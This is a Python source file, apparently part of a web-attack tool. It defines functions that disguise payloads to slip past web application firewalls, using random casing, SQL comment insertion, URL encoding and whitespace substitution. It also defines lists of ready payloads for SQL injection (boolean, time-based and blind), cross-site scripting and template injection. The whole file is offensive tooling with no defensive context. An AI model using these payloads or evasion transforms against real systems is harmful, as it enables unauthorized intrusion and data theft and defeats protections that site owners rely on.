import urllib.parse
import random

def case_variation(payload):
    result = ""
    for char in payload:
        if random.random() > 0.5:
            result += char.upper()
        else:
            result += char.lower()
    return result

def comment_insertion(payload):
    keywords = ["SELECT", "UNION", "WHERE", "FROM", "AND", "OR"]
    result = payload
    for kw in keywords:
        if kw in result.upper():
            result = result.upper().replace(kw, kw[:2] + "/**/" + kw[2:])
    return result

def url_encode(payload):
    return urllib.parse.quote(payload)

def whitespace_bypass(payload):
    return payload.replace(" ", "/**/")

def get_waf_bypass_payloads(vuln_type):
    if vuln_type == "sqli":
        return [
            "' OR '1'='1' -- -",
            "' OR/**/1=1-- -",
            "%27%20OR%201%3D1--",
            "' oR '1'='1",
            "'/**/OR/**/1=1--"
        ]
    elif vuln_type == "xss":
        return [
            "<ScRiPt>alert(1)</ScRiPt>",
            "%3Cscript%3Ealert(1)%3C/script%3E",
            "<img/src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
            "<SCRIPT>alert(1)</SCRIPT>"
        ]
    elif vuln_type == "time_sqli":
        return [
            "' AND SLEEP(5)-- -",
            "'/**/AND/**/SLEEP(5)--",
            "%27%20AND%20SLEEP(5)--",
            "' AND/**/SLEEP(5)-- -",
            "1'/**/AND/**/SLEEP(5)--"
        ]
    elif vuln_type == "ssti":
        return [
            "{{7*7}}",
            "${7*7}",
            "{{7*'7'}}",
            "{{'7'*7}}",
            "{{config}}"
        ]
    elif vuln_type == "blind_sqli":
        return [
            "1'/**/AND/**/1=1-- -",
            "1'/**/AND/**/1=2-- -",
            "%271%20AND%201%3D1--",
            "1' AND/**/1=1-- -",
            "1' AND/**/1=2-- -"
        ]
    else:
        return [
            "' OR '1'='1",
            "<ScRiPt>alert(1)</ScRiPt>",
            "{{7*7}}",
            "' AND SLEEP(5)--",
            "1' AND 1=1--"
        ]
